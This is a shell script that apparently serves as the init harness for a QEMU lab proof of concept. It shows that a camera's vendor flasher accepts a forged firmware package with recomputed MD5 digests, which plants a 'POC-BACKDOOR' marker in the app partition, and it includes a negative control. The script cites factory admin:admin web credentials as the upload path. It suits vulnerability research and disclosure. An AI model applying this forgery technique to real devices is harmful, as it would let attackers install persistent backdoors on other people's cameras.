#!/bin/sh
# B07-23 lab init (PID 1), run as root inside qemu-system-aarch64 -M virt (TCG), generic kernel.
# Userland = vendor 'NVT initramfs' cpio (busybox, glibc 2.30) + vendor /usr/bin,/usr/lib from the
# RW ext4 partition, i.e. the file system shipped in update v0.0.0000.78. There is no Novatek
# hardware in QEMU: the eMMC partition nodes /dev/mmcblk2pN are plain files and the two MCU UARTs
# are a spare pl011 port and a virtual console. The flasher chain (thanos, 7za, simg2img, busybox,
# libcrypto) is the unmodified vendor code from the update package / firmware.
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
# library search path exactly as exported by the vendor /etc/profile (no ld.so.cache in the image)
export LD_LIBRARY_PATH="/lib:/usr/local/lib:/usr/lib"
[ -d /proc/self ] || mount -t proc proc /proc
mount -t sysfs sysfs /sys 2>/dev/null
mount -t devtmpfs devtmpfs /dev 2>/dev/null
mkdir -p /dev/pts /dev/shm /tmp /var/tmp /var/log /mnt/sky /mnt/update /mnt/var
ln -sfn /lab/app /mnt/app
echo
echo "=== LAB B07-23 start ==="
uname -a
echo "[lab] busybox: $(/bin/busybox 2>&1 | sed -n 1p | cut -c1-52)"
echo "[lab] libc: $(cd /lib && echo libc-*.so)"
echo "[lab] shipped tools: $(ls -l /usr/bin/7za /bin/simg2img 2>&1 | awk '{printf "%s(%s bytes) ", $9, $5}')"
# thanos needs two real ttys (tcflush/tcgetattr are checked): the power-MCU UART becomes the extra
# pl011 port QEMU adds for the 2nd -serial option, the Toshiba ISP UART a kernel virtual console
if [ -e /dev/ttyAMA1 ]; then ln -sf /dev/ttyAMA1 /dev/ttyS1; else ln -sf /dev/tty1 /dev/ttyS1; fi
if [ -e /dev/ttyAMA2 ]; then ln -sf /dev/ttyAMA2 /dev/ttyS3; else ln -sf /dev/tty1 /dev/ttyS3; fi
echo "[lab] /dev/ttyS1 -> $(readlink /dev/ttyS1)  /dev/ttyS3 -> $(readlink /dev/ttyS3)"
# factory data stand-in: active A/B slot 1 -> thanos must write the slot-2 side (p14 p4 p5 p6)
printf 'aver-boot-part:1' > /mnt/var/partition.cfg
for n in 1 2 3 4 5 6 8 13 14; do dd if=/dev/zero of=/dev/mmcblk2p$n bs=4096 count=1 2>/dev/null; done
. /lab/reference.txt
echo "[lab] partition.cfg before update: $(cat /mnt/var/partition.cfg)"
echo "[lab] /mnt/app/aver/go.sh as shipped (vendor appfs): $(wc -l < /mnt/app/aver/go.sh) lines"
echo "[lab]   md5 $(md5sum < /mnt/app/aver/go.sh | cut -c1-32)"

run_thanos()   # $1 = label ; polls the flasher log for its final line
{
    "$TH" go 2>&1 | tee "$TL" &
    TP=$!
    i=0
    while [ $i -lt 540 ]; do
        if grep -q -e 'isp done' -e 'isp error' "$TL" 2>/dev/null; then break; fi
        if ! kill -0 $TP 2>/dev/null; then break; fi
        sleep 2
        i=$((i+1))
    done
    j=0
    while [ $j -lt 15 ] && kill -0 $TP 2>/dev/null; do sleep 1; j=$((j+1)); done
    if kill -0 $TP 2>/dev/null; then
        echo "[lab] $1: flasher still running 15 s after its final line (its MCU threads keep retrying"
        echo "          without the Toshiba/NUC chips) -> killed here; on the camera this is the reboot"
        killall -9 thanos
        sleep 1
    else
        echo "[lab] $1: flasher exited by itself ${j} s after its final line"
    fi
}

echo
echo "=== LAB step 1: web-upload stand-in. After POST /system/ (lighttpd Basic auth, factory"
echo "    admin:admin) the root FastCGI 'system' runs: tar -C /mnt/update -xvf /mnt/sky/isp.tar"
echo "    The attacker-built package is unpacked the same way from /lab/isp_forged.tar"
tar -C /mnt/update -xf /lab/isp_forged.tar
echo "[lab] tar rc=$?"
echo "[lab] package version.txt       : $(cat /mnt/update/update/ISP/Bin/version.txt)"
echo "[lab] package appfs.full.md5    : $(cat /mnt/update/update/ISP/Kernel/appfs.full.md5)   <- recomputed by attacker"
echo "[lab] vendor appfs.full.md5     : $vendor_appfs_full_md5"
TH=/mnt/update/update/ISP/Bin/thanos
echo "[lab] flasher to run            : $TH"
echo "[lab]   md5 $(md5sum < $TH | cut -c1-32), $(ls -l $TH | awk '{print $5}') bytes (vendor update/ISP/Bin/thanos, unmodified)"
echo
echo "=== LAB step 2: run the unmodified vendor flasher: $TH go"
TL=/lab/thanos_poc.log
run_thanos "forged package"
echo
echo "=== LAB step 3: negative control. Same package, but fdt.md5 replaced by a wrong digest"
echo "    (no recomputation possible) -> the flasher must abort at the first partition"
rm -rf /mnt/update/update
tar -C /mnt/update -xf /lab/isp_forged.tar
echo "$vendor_kernel_md5" > /mnt/update/update/ISP/Kernel/fdt.md5
echo "[lab] partition.cfg before control: $(cat /mnt/var/partition.cfg)"
TL=/lab/thanos_ctl.log
run_thanos "negative control"
echo
echo "=== LAB result ==="
echo "[lab] partition.cfg after        : $(cat /mnt/var/partition.cfg)   (flipped by the forged package, untouched by the control)"
echo "[lab] forged appfs.full.md5      : $forged_appfs_full_md5"
echo "[lab] vendor appfs.full.md5      : $vendor_appfs_full_md5"
echo "[lab] ext4 blocks of /aver/go.sh inside the flashed appfs partition /dev/mmcblk2p6:"
echo "[lab]   block 24966 (forged image): $(dd if=/dev/mmcblk2p6 bs=4096 skip=24966 count=2 2>/dev/null | grep -a -c 'POC-BACKDOOR') marker line(s)"
echo "[lab]     $(dd if=/dev/mmcblk2p6 bs=4096 skip=24966 count=2 2>/dev/null | grep -a 'POC-BACKDOOR ran' | cut -c1-100)"
echo "[lab]   block 43828 (vendor image): $(dd if=/dev/mmcblk2p6 bs=4096 skip=43828 count=2 2>/dev/null | grep -a -c 'POC-BACKDOOR') marker line(s)"
echo "[lab] whole 192 MB partition scan: $(grep -a -c 'POC-BACKDOOR' /dev/mmcblk2p6) marker line(s)"
echo "[lab] flasher log, forged package (key lines):"
grep -e 'appfs.dat -p' -e 'simg2img' -e 'mmcblk2p' -e 'isp_info' -e 'isp done' -e 'isp error' /lab/thanos_poc.log | cut -c1-150 | sed 's/^/[lab]   /'
echo "[lab] flasher log, negative control (key lines):"
grep -e 'compare_integrity' -e 'mmcblk2p' -e 'isp done' -e 'isp error' /lab/thanos_ctl.log | cut -c1-150 | sed 's/^/[lab]   /'
echo "=== LAB B07-23 end ==="
sync
poweroff -f
